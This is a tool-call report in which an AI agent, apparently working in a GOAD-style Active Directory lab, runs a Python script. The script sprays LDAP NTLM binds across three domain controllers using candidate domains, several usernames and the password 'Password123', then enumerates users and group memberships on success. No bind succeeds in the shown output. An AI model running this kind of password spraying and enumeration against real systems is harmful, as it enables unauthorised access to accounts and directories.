# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-4
- **Identifier**: ldap_ntlm_bind_shortname_domai
- **Call ID**: 3FvrAxNzx9tHXzwsmiJTxKM3Jmr

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    python3 - <<'PYEOF'
    import os, sys
    os.environ['OPENSSL_CONF'] = '/dev/null'
    from ldap3 import Server, Connection, ALL, NTLM, SUBTREE
    from ldap3.core.exceptions import LDAPBindError, LDAPSocketOpenError

    # 短名(NETBIOS)尝试找出 .22/.23 真实所属域, 并对每个候选域做 LDAP NTLM bind
    # 候选 NETBIOS 名: SEVENKINGDOMS / NORTH / ESSOS / CASTELBLACK / BRAAVOS / KINGSLANDING / WINTERFELL / MEEREEN

    DOMAIN_CANDIDATES = ['SEVENKINGDOMS', 'NORTH', 'ESSOS', 'CASTELBLACK', 'BRAAVOS',
                         'KINGSLANDING', 'WINTERFELL', 'MEEREEN']

    CREDS = [
        ('admin', 'Password123'),
        ('tyrion.lannister', 'Password123'),
        ('daenerys.targaryen', 'Password123'),
        ('jon.snow', 'Password123'),
        ('arya.stark', 'Password123'),
    ]

    DCS = ['192.168.56.10', '192.168.56.11', '192.168.56.12']

    print('=== LDAP NTLM bind with short NETBIOS domain ===')
    for dc in DCS:
        for user, pwd in CREDS:
            for dom in DOMAIN_CANDIDATES:
                try:
                    s = Server(f'ldap://{dc}:389', get_info=ALL, connect_timeout=4)
                    c = Connection(s, user=f'{dom}\\{user}', password=pwd, authentication=NTLM, auto_bind=True, receive_timeout=6)
                    if c.bound:
                        print(f'  *** SUCCESS: {dom}\\{user}@{dc} -> rootDSE.serverName={s.info.server_name if s.info else "?"}, namingContext={s.info.naming_contexts if s.info else "?"}')
                        # 尝试简单查询一个已知对象确认深度权限
                        try:
                            c.search(search_base=s.info.naming_contexts[0] if s.info and s.info.naming_contexts else 'DC=' + dom + ',DC=local',
                                     search_filter='(objectClass=user)', search_scope=SUBTREE, attributes=['sAMAccountName','memberOf','userAccountControl'], size_limit=3)
                            print(f'    query result entries={len(c.entries)} sample={[str(e.sAMAccountName) for e in c.entries[:3]]}')
                        except Exception as qe:
                            print(f'    search ERR: {str(qe)[:80]}')
                        c.unbind()
                        break  # 该凭据在该 DC 上找到域归属, 跳出 dom 循环
                except LDAPBindError as e:
                    pass
                except LDAPSocketOpenError:
                    break  # 端口不可达, 跳到下个 DC
                except Exception as e:
                    pass
    PYEOF
shell: ""
timeout: 90
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 90 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_1885440443.sh
[info] Stdout(stream):
=== LDAP NTLM bind with short NETBIOS domain ===

[info] Execution completed in 1s
``````````

## STDERR

(empty)
